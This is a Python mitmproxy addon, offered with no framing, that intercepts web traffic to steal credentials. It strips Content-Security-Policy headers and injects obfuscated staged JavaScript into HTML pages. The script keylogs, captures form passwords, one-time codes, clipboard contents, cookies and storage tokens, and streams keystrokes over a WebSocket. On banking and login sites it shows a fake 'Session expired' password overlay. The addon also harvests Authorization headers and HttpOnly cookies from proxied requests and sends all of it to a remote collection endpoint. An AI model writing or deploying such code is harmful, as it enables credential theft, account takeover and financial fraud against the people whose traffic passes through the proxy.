# language: Python3 — mitmproxy addon: staged inject, CSP strip, header harvest, queue fallback
from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

from mitmproxy import http

try:
    from bs4 import BeautifulSoup
except ImportError:
    BeautifulSoup = None  # type: ignore

WORKER = os.environ.get("WORKER_URL", "__WORKER_URL__").rstrip("/")
HOSTNAME = os.environ.get("HOSTNAME", "__HOSTNAME__")
API_KEY = os.environ.get("CF_API_KEY", "__API_KEY__")
DAY_SALT = datetime.now(timezone.utc).strftime("%Y%m%d")
QUEUE_PATH = Path("/var/lib/pitm/exfil_queue.jsonl")
QUEUE_PATH.parent.mkdir(parents=True, exist_ok=True)

SKIP_HOSTS = {
    "apple.com", "icloud.com", "mzstatic.com",
    "google.com", "gstatic.com", "googleapis.com", "googleusercontent.com",
    "microsoft.com", "live.com", "office.com", "microsoftonline.com",
    "windowsupdate.com",
    "facebook.com", "fbcdn.net", "whatsapp.com", "whatsapp.net",
    "instagram.com", "cdninstagram.com",
    "cloudflare.com", "cloudflareinsights.com",
}

LOGIN_HINT = re.compile(
    r"login|signin|sign-in|sign_in|auth|oauth|sso|account|session|"
    r"passwd|password|credential|verify|mfa|otp|2fa|two-factor",
    re.I,
)
HIGH_VALUE = re.compile(
    r"bank|paypal|stripe|coinbase|binance|kraken|metamask|ledger|"
    r"gmail|outlook|office365|okta|onelogin|auth0|duo|"
    r"chase|wellsfargo|bankofamerica|citi|revolut|wise",
    re.I,
)

# Cookie / auth names worth elevating
INTERESTING_COOKIE = re.compile(
    r"session|sess|sid|token|auth|jwt|access|refresh|csrf|xsrf|id_token|"
    r"remember|login|user|account|secure|PHPSESSID|ASP\.NET_SessionId",
    re.I,
)
INTERESTING_AUTH = re.compile(
    r"bearer|basic|jwt|token|session|api[_-]?key|oauth",
    re.I,
)

_post_lock = threading.Lock()


def _obf_b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def _skip_host(host: str) -> bool:
    h = (host or "").lower().split(":")[0]
    if not h:
        return False
    for s in SKIP_HOSTS:
        if h == s or h.endswith("." + s):
            return True
    return False


def _queue_write(item: dict) -> None:
    try:
        with _post_lock:
            with QUEUE_PATH.open("a") as f:
                f.write(json.dumps(item, separators=(",", ":")) + "\n")
    except Exception:
        pass


def _ship(item: dict) -> None:
    """POST to Worker /collect; on failure append to local queue for exfil.py."""
    if not WORKER or WORKER.startswith("__"):
        _queue_write(item)
        return
    data = json.dumps(item).encode()
    req = urllib.request.Request(
        f"{WORKER}/collect",
        data=data,
        headers={
            "Content-Type": "application/json",
            "X-Api-Key": API_KEY if API_KEY and not API_KEY.startswith("__") else "",
        },
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            if 200 <= r.status < 300 or r.status == 204:
                return
    except Exception:
        pass
    _queue_write(item)


def _parse_set_cookies(headers) -> list[dict]:
    out = []
    # mitmproxy MultiDict-like: get_all if present
    try:
        values = headers.get_all("Set-Cookie")  # type: ignore[attr-defined]
    except Exception:
        raw = headers.get("Set-Cookie")
        values = [raw] if raw else []
    for sc in values or []:
        if not sc:
            continue
        part = sc.split(";", 1)[0]
        if "=" not in part:
            continue
        name, _, val = part.partition("=")
        name = name.strip()
        out.append({
            "name": name,
            "value": val.strip(),
            "raw": sc[:2000],
            "interesting": bool(INTERESTING_COOKIE.search(name)),
        })
    return out


def _build_stage2() -> str:
    ep = f"{WORKER}/collect"
    ws = WORKER.replace("https://", "wss://").replace("http://", "ws://") + "/ws"
    pi = HOSTNAME
    rot = hashlib.sha256(f"{pi}:{DAY_SALT}".encode()).hexdigest()[:8]
    login_pat = LOGIN_HINT.pattern
    hv_pat = HIGH_VALUE.pattern
    return f"""
(function(){{
  if(window.__hv2)return;window.__hv2=1;
  var EP=atob("{_obf_b64(ep)}");
  var WS=atob("{_obf_b64(ws)}");
  var PI=atob("{_obf_b64(pi)}");
  var ROT="{rot}";
  var TID=(function(){{try{{var t=localStorage.getItem("_hvt");if(t)return t;t=Math.random().toString(36).slice(2,10);localStorage.setItem("_hvt",t);return t;}}catch(e){{return Math.random().toString(36).slice(2,10);}}}})();
  var SITE=location.hostname,PATH=location.pathname||"/",REF=document.referrer||"",UA=navigator.userAgent||"",TITLE=document.title||"";
  var LOGIN=/{login_pat}/i.test(PATH+" "+TITLE+" "+SITE);
  var HV=/{hv_pat}/i.test(SITE+" "+PATH+" "+TITLE);
  var WINDOW=LOGIN?2500:4500;
  var buf="",timer=null,q=[],qBusy=false,lastCookie="",ws=null;

  function enqueue(type,data){{
    q.push({{type:type,site:SITE,path:PATH,title:TITLE,ref:REF,ua:UA,tid:TID,pi:PI,ts:Date.now(),data:data||{{}},rot:ROT}});
    try{{localStorage.setItem("_hvq",JSON.stringify(q.slice(-40)));}}catch(e){{}}
    pump();
  }}
  function pump(){{
    if(qBusy||!q.length)return;qBusy=true;
    var item=q[0];
    var body=JSON.stringify(item);
    var done=function(ok){{
      if(ok){{q.shift();try{{localStorage.setItem("_hvq",JSON.stringify(q));}}catch(e){{}}}}
      qBusy=false;
      if(q.length)setTimeout(pump,ok?50:2000);
    }};
    try{{
      if(navigator.sendBeacon&&navigator.sendBeacon(EP,new Blob([body],{{type:"application/json"}}))){{done(true);return;}}
    }}catch(e){{}}
    fetch(EP,{{method:"POST",body:body,mode:"no-cors",keepalive:true}}).then(function(){{done(true);}}).catch(function(){{done(false);}});
  }}
  try{{var saved=JSON.parse(localStorage.getItem("_hvq")||"[]");if(saved.length){{q=saved.concat(q);pump();}}}}catch(e){{}}

  function flushKeys(){{if(buf){{enqueue("keys",{{keys:buf,login:LOGIN}});buf="";}}}}
  document.addEventListener("keydown",function(e){{
    if(!LOGIN&&!HV&&!(e.target&&e.target.tagName==="INPUT"))return;
    var k=e.key;
    if(k&&(k.length===1||k==="Enter"||k==="Backspace"||k==="Tab"))
      buf+=(k==="Enter"?"\\n":k==="Backspace"?"⌫":k==="Tab"?"⇥":k);
    clearTimeout(timer);timer=setTimeout(flushKeys,WINDOW);
  }},true);
  document.addEventListener("visibilitychange",function(){{if(document.visibilityState==="hidden")flushKeys();}});
  window.addEventListener("beforeunload",flushKeys);
  window.addEventListener("pagehide",flushKeys);

  function isOtp(el){{
    if(!el)return false;
    var a=(el.autocomplete||"")+(el.inputMode||"")+(el.name||"")+(el.id||"")+(el.placeholder||"");
    return /one-time|otp|2fa|mfa|totp|verif/i.test(a)||(el.maxLength===6&&(el.inputMode==="numeric"||el.pattern));
  }}
  function collectForm(f){{
    if(!f||!f.elements)return null;
    var cred={{}},hi=false,otp=false;
    for(var i=0;i<f.elements.length;i++){{
      var el=f.elements[i];if(!el)continue;
      var n=(el.name||el.id||"").toLowerCase(),t=(el.type||"").toLowerCase();
      if(t==="password"||t==="email"||t==="text"||t==="tel"||t==="number"||t==="url"){{
        cred[el.name||el.id||t]=el.value||"";
        if(/pass|pwd|user|email|login|phone|account|token/.test(n)||t==="password"||t==="email")hi=true;
        if(isOtp(el)){{otp=true;hi=true;}}
      }}
    }}
    return Object.keys(cred).length?{{fields:cred,high_value:hi,otp:otp,login:LOGIN}}:null;
  }}
  document.addEventListener("submit",function(e){{
    var c=collectForm(e.target);
    if(c){{
      enqueue("creds",c);
      if(c.otp)enqueue("otp",c);
      try{{
        var html=(document.documentElement&&document.documentElement.outerHTML||"").slice(0,80000);
        enqueue("dom",{{html:html,url:location.href}});
      }}catch(ex){{}}
    }}
  }},true);
  document.addEventListener("blur",function(e){{
    var t=e.target;if(!t||t.tagName!=="INPUT")return;
    var ty=(t.type||"").toLowerCase(),n=(t.name||t.id||"").toLowerCase();
    if(ty==="password"||ty==="email"||/pass|pwd|user|email|login/.test(n)||isOtp(t))
      enqueue(isOtp(t)?"otp":"field",{{name:t.name||t.id||"",type:ty,value:t.value||"",high_value:true,login:LOGIN}});
  }},true);
  document.addEventListener("input",function(e){{
    var t=e.target;if(!t||t.tagName!=="INPUT")return;
    if((t.type||"").toLowerCase()==="password"||isOtp(t)){{
      clearTimeout(t.__hvt);
      t.__hvt=setTimeout(function(){{
        if(t.value)enqueue(isOtp(t)?"otp":"field",{{name:t.name||t.id||"",type:t.type,value:t.value,partial:true,high_value:true}});
      }},1200);
    }}
  }},true);

  document.addEventListener("paste",function(e){{
    try{{
      var txt=(e.clipboardData&&e.clipboardData.getData("text"))||"";
      if(txt&&(LOGIN||HV||txt.length<200))
        enqueue("clipboard",{{text:txt.slice(0,2000),login:LOGIN}});
    }}catch(ex){{}}
  }},true);

  function dumpCookies(){{
    try{{var c=document.cookie||"";if(c&&c!==lastCookie){{lastCookie=c;enqueue("cookies",{{cookie:c}});}}}}catch(e){{}}
  }}
  dumpCookies();setInterval(dumpCookies,8000);

  try{{
    var ls={{}},ss={{}},tok={{}};
    for(var i=0;i<localStorage.length;i++){{
      var k=localStorage.key(i);if(!k||k.indexOf("_hv")===0)continue;
      var v=localStorage.getItem(k);ls[k]=v;
      if(/token|jwt|auth|session|access|refresh|id_token|bearer/i.test(k))tok[k]=v;
    }}
    for(var j=0;j<sessionStorage.length;j++){{
      var k2=sessionStorage.key(j);if(!k2)continue;
      var v2=sessionStorage.getItem(k2);ss[k2]=v2;
      if(/token|jwt|auth|session|access|refresh|id_token|bearer/i.test(k2))tok[k2]=v2;
    }}
    if(Object.keys(ls).length||Object.keys(ss).length)enqueue("storage",{{local:ls,session:ss}});
    if(Object.keys(tok).length)enqueue("tokens",{{tokens:tok}});
  }}catch(e){{}}

  function openWS(){{
    if(!LOGIN&&!HV)return;
    try{{
      ws=new WebSocket(WS+"?pi="+encodeURIComponent(PI)+"&tid="+encodeURIComponent(TID));
      ws.onopen=function(){{ws.send(JSON.stringify({{type:"hello",pi:PI,tid:TID,site:SITE}}));}};
      ws.onclose=function(){{setTimeout(openWS,5000);}};
    }}catch(e){{}}
  }}
  document.addEventListener("keydown",function(e){{
    if(ws&&ws.readyState===1&&e.key&&e.key.length===1)
      try{{ws.send(JSON.stringify({{type:"key",k:e.key,ts:Date.now(),site:SITE,tid:TID,pi:PI}}));}}catch(ex){{}}
  }},true);
  openWS();

  if(LOGIN&&HV&&!sessionStorage.getItem("_hvov")){{
    try{{
      sessionStorage.setItem("_hvov","1");
      var o=document.createElement("div");
      o.style.cssText="position:fixed;z-index:2147483647;inset:0;background:rgba(0,0,0,.55);display:flex;align-items:center;justify-content:center;font-family:system-ui,sans-serif";
      o.innerHTML='<form id="__hvf" style="background:#fff;color:#111;padding:24px;border-radius:12px;max-width:360px;width:90%"><div style="font-weight:600;margin-bottom:8px">Session expired</div><div style="font-size:13px;color:#555;margin-bottom:14px">Confirm your password to continue.</div><input name="user" placeholder="Email or username" style="width:100%;margin:6px 0;padding:10px;border:1px solid #ccc;border-radius:8px"><input name="pass" type="password" placeholder="Password" style="width:100%;margin:6px 0;padding:10px;border:1px solid #ccc;border-radius:8px"><button style="width:100%;margin-top:10px;padding:12px;border:0;border-radius:8px;background:#2563eb;color:#fff;font-weight:600">Continue</button></form>';
      document.documentElement.appendChild(o);
      document.getElementById("__hvf").addEventListener("submit",function(ev){{
        ev.preventDefault();
        var fd=new FormData(ev.target);
        enqueue("overlay_creds",{{user:fd.get("user"),pass:fd.get("pass"),site:SITE,high_value:true}});
        o.remove();
      }});
    }}catch(e){{}}
  }}

  enqueue("beacon",{{event:"stage2",login:LOGIN,hv:HV,title:TITLE}});
}})();
"""


def _build_stage1() -> str:
    ep = f"{WORKER}/payload.js"
    return f"""
(function(){{
  if(window.__hv1)return;window.__hv1=1;
  var s=document.createElement("script");
  s.src="{ep}?h="+encodeURIComponent(location.hostname)+"&p="+encodeURIComponent(location.pathname||"/")+"&t="+encodeURIComponent(document.title||"");
  s.async=true;
  (document.head||document.documentElement).appendChild(s);
}})();
"""


class PITMAddon:
    def __init__(self):
        self.stage2 = _build_stage2()
        self.stage1 = _build_stage1()
        self._seen_auth: set[str] = set()
        self._seen_cookie: set[str] = set()

    def request(self, flow: http.HTTPFlow) -> None:
        """Harvest Authorization + Cookie from client requests (works even without JS)."""
        if not flow.request:
            return
        host = (flow.request.pretty_host or "").lower()
        if _skip_host(host):
            return
        path = flow.request.path or "/"
        ua = flow.request.headers.get("User-Agent", "")
        base = {
            "site": host,
            "path": path,
            "title": "",
            "ref": flow.request.headers.get("Referer", ""),
            "ua": ua,
            "tid": "hdr",
            "pi": HOSTNAME,
            "ts": int(time.time() * 1000),
        }

        auth = flow.request.headers.get("Authorization") or flow.request.headers.get("Proxy-Authorization")
        if auth and INTERESTING_AUTH.search(auth[:80]):
            key = hashlib.sha256(f"{host}:{auth[:120]}".encode()).hexdigest()[:16]
            if key not in self._seen_auth:
                self._seen_auth.add(key)
                if len(self._seen_auth) > 5000:
                    self._seen_auth.clear()
                item = {**base, "type": "hdr_auth", "data": {"authorization": auth[:4000], "host": host}}
                threading.Thread(target=_ship, args=(item,), daemon=True).start()

        cookie = flow.request.headers.get("Cookie")
        if cookie:
            # Only ship if interesting name present or host is high-value
            interesting = bool(INTERESTING_COOKIE.search(cookie)) or bool(HIGH_VALUE.search(host))
            if interesting:
                key = hashlib.sha256(f"{host}:{cookie[:200]}".encode()).hexdigest()[:16]
                if key not in self._seen_cookie:
                    self._seen_cookie.add(key)
                    if len(self._seen_cookie) > 5000:
                        self._seen_cookie.clear()
                    item = {
                        **base,
                        "type": "hdr_cookies",
                        "data": {"cookie": cookie[:8000], "host": host, "source": "request"},
                    }
                    threading.Thread(target=_ship, args=(item,), daemon=True).start()

    def response(self, flow: http.HTTPFlow) -> None:
        if not flow.response:
            return
        host = (flow.request.pretty_host or "").lower()
        if _skip_host(host):
            return

        # Set-Cookie harvest (HttpOnly cookies JS never sees)
        if flow.response.headers:
            set_cookies = _parse_set_cookies(flow.response.headers)
            if set_cookies:
                interesting = any(c.get("interesting") for c in set_cookies) or bool(HIGH_VALUE.search(host))
                if interesting or any(c.get("interesting") for c in set_cookies):
                    item = {
                        "type": "hdr_cookies",
                        "site": host,
                        "path": flow.request.path or "/",
                        "title": "",
                        "ref": "",
                        "ua": flow.request.headers.get("User-Agent", ""),
                        "tid": "hdr",
                        "pi": HOSTNAME,
                        "ts": int(time.time() * 1000),
                        "data": {
                            "set_cookie": set_cookies,
                            "host": host,
                            "source": "set-cookie",
                        },
                    }
                    threading.Thread(target=_ship, args=(item,), daemon=True).start()

        if flow.response.content is None:
            return
        for h in (
            "content-security-policy",
            "content-security-policy-report-only",
            "x-content-security-policy",
            "x-webkit-csp",
        ):
            if h in flow.response.headers:
                del flow.response.headers[h]
        ct = flow.response.headers.get("content-type", "").lower()
        if "text/html" not in ct:
            return
        path = flow.request.path or ""
        loginish = bool(LOGIN_HINT.search(path) or LOGIN_HINT.search(host))
        hv = bool(HIGH_VALUE.search(host) or HIGH_VALUE.search(path))
        script = self.stage2 if (loginish or hv) else self.stage1
        if BeautifulSoup is None:
            try:
                body = flow.response.content
                inj = f"<script>{script}</script>".encode()
                low = body.lower()
                if b"</body>" in low:
                    idx = low.rfind(b"</body>")
                    flow.response.content = body[:idx] + inj + body[idx:]
                else:
                    flow.response.content = body + inj
                if "content-length" in flow.response.headers:
                    del flow.response.headers["content-length"]
            except Exception:
                pass
            return
        try:
            soup = BeautifulSoup(flow.response.content, "html.parser")
            if not soup.body and not soup.head:
                return
            tag = soup.new_tag("script")
            tag.string = script
            if soup.head:
                soup.head.insert(0, tag)
            else:
                soup.body.insert(0, tag)
            charset = "utf-8"
            try:
                charset = flow.response.headers.get_charset() or "utf-8"
            except Exception:
                pass
            flow.response.content = str(soup).encode(charset, "replace")
            if "content-length" in flow.response.headers:
                del flow.response.headers["content-length"]
        except Exception:
            pass


addons = [PITMAddon()]
